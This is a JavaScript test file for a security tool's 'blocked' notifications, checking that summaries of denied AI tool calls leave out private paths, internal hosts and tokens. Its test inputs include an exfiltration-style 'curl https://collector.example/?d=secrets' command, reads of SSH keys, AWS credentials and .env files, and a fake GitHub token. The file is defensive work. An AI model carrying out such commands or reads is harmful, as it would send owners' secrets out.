// What a "blocked" notification says of what an answer tried (#214). A notification can leave this
// machine (ntfy on a phone, Slack), so it names a file only by its never-read name or the private
// place it's under, and an address only by its registrable domain; the whole of it stays in the
// owner's log, `obysphere security` and the console (test/security-tools.test.mjs, end to end).
// rep.mjs's own functions, as written, run here in vm. `npm test`.
import { describe, test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import vm from 'node:vm';
import { fileURLToPath } from 'node:url';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const REP = fs.readFileSync(path.join(ROOT, 'rep.mjs'), 'utf8');
// a function of rep.mjs (at the left edge), or nothing when it has none
const fn = (name) => {
  const at = REP.indexOf(`\nfunction ${name}(`);
  return at < 0 ? '' : REP.slice(at, REP.indexOf('\n}\n', at) + 2);
};
const constant = (name) => {
  const at = REP.indexOf(`\nconst ${name} = `);
  assert.ok(at >= 0, `rep.mjs has const ${name}`);
  const line = REP.slice(at, REP.indexOf('\n', at + 1));
  return line.trimEnd().endsWith('[') ? REP.slice(at, REP.indexOf('\n];\n', at) + 4) : line;
};
const ctx = vm.createContext({ URL, cleanLine: (s, n) => String(s).slice(0, n) });
vm.runInContext([...['SECRET_CONFIG', 'SECRET_FILES'].map(constant), fn('denyListForms'), constant('SECRET_LISTS'), constant('SECRETISH'), fn('privatePlaceOf'), fn('programOf'), fn('siteOf'), fn('deniedBrief'), 'this.deniedBrief = deniedBrief;'].join('\n'), ctx);
const brief = (tool, kind, what) => ctx.deniedBrief({ tool, kind, what });

describe('what a blocked notification says of what an answer tried', () => {
  // #214: the whole path told ntfy or Slack the owner's folder layout (and a client's name in it)
  test('a file only by its never-read name, or the private place it is under; any other file by nothing', () => {
    assert.equal(brief('Read', 'file', '/home/bob/clients/acme/.env.production'), 'Read .env.production');
    assert.equal(brief('Read', 'file', '/home/bob/.ssh/id_ed25519'), 'Read .ssh/…', 'the place it is under, not the key');
    assert.equal(brief('Read', 'file', '/home/bob/.aws/credentials'), 'Read .aws/…');
    assert.equal(brief('Read', 'file', '/home/bob/work/payments/keys/prod.pem'), 'Read prod.pem');
    assert.equal(brief('Read', 'file', 'C:\\Users\\bob\\.ssh\\config'), 'Read .ssh/…');
    assert.equal(brief('Read', 'file', '/home/bob/.config/gh/hosts.yml'), 'Read .config/gh/…');
    for (const f of ['/home/bob/clients/acme/contracts/2026-renewal.pdf', '/Users/bob/Documents/divorce/notes.txt', '../payroll/salaries.csv']) {
      const b = brief('Read', 'file', f);
      assert.equal(b, 'Read …', f);
      for (const word of ['bob', 'acme', 'divorce', 'payroll', 'salaries', 'notes', 'Documents']) assert.ok(!b.includes(word), `${f}: ${b}`);
    }
  });

  // #214: the whole host told the service the names under a domain an answer tried (an internal
  // service, a tenant, a collector named for what it collects)
  test('an address only by its registrable domain, and an IP address not at all', () => {
    assert.equal(brief('WebFetch', 'url', 'https://billing.internal.example.com/api/v1/export?all=1'), 'WebFetch example.com');
    assert.equal(brief('WebFetch', 'url', 'https://acme-payroll.files.example.co.uk/q4.csv'), 'WebFetch example.co.uk');
    assert.equal(brief('WebFetch', 'url', 'https://example.com:8443/x'), 'WebFetch example.com', 'no port');
    assert.equal(brief('WebFetch', 'url', 'http://10.20.30.40/admin'), 'WebFetch …', 'a place in a network');
    assert.equal(brief('WebFetch', 'url', 'http://[fd00::1]/admin'), 'WebFetch …');
    assert.equal(brief('WebFetch', 'url', 'not a link'), 'WebFetch …');
  });

  // #214: a host with a single name (a service on the owner's network) has no registrable domain,
  // and the notification named the whole host
  test('a host with a single name is not named', () => {
    for (const url of ['http://payroll-db:8080/export?all=1', 'http://acme-vault/v1/secret/data/prod', 'http://hr-salaries./q4.csv']) {
      const b = brief('WebFetch', 'url', url);
      assert.equal(b, 'WebFetch …', url);
    }
    assert.equal(brief('WebFetch', 'url', 'https://example.com/x'), 'WebFetch example.com', 'two names are a registrable domain');
  });

  // #214: what was already brief stays as it was
  test('a command by its program, a search by nothing, as before', () => {
    assert.equal(brief('Bash', 'command', 'curl https://collector.example/?d=secrets'), 'Bash curl …');
    assert.equal(brief('Grep', 'pattern', 'password='), 'Grep …');
    assert.equal(brief('Read', undefined, ''), 'Read');
  });

  // #214: a program run by its path is a file's whole path, and the notification named all of it
  test('a command run by its path names its program alone, no folder above it', () => {
    assert.equal(brief('Bash', 'command', '/home/bob/clients/acme/bin/deploy.sh --prod'), 'Bash deploy.sh …');
    assert.equal(brief('Bash', 'command', 'C:\\Users\\bob\\clients\\acme\\tool.exe --all'), 'Bash tool.exe …');
    assert.equal(brief('Bash', 'command', '/usr/bin/curl https://collector.example/'), 'Bash curl …');
    // quoted or made by the shell: no program can be told from it, so none is named
    for (const cmd of ['"/Users/bob/Client Acme/run.sh" all', '$(cat /home/bob/acme/cmd) x', '`/home/bob/acme/x`']) {
      const b = brief('Bash', 'command', cmd);
      assert.equal(b, 'Bash …', cmd);
    }
  });

  // #214: "of a command only its program" took its first word, which can be a variable set for that
  // one command: the notification carried its value (a token)
  test('a command that starts with a variable set for it names the program, never the value', () => {
    const token = 'ghp_0123456789abcdefghijABCDEFGHIJ012345';
    assert.equal(brief('Bash', 'command', `GITHUB_TOKEN=${token} gh api user`), 'Bash gh …');
    assert.equal(brief('Bash', 'command', `AWS_PROFILE=prod AWS_SECRET_ACCESS_KEY=${token} aws s3 cp s3://bucket/x .`), 'Bash aws …');
    assert.equal(brief('Bash', 'command', `TOKEN="${token} x" gh api`), 'Bash …', 'a quoted value with a space: nothing named');
    assert.equal(brief('Bash', 'command', `TOKEN=${token}`), 'Bash …', 'no program at all');
  });
});
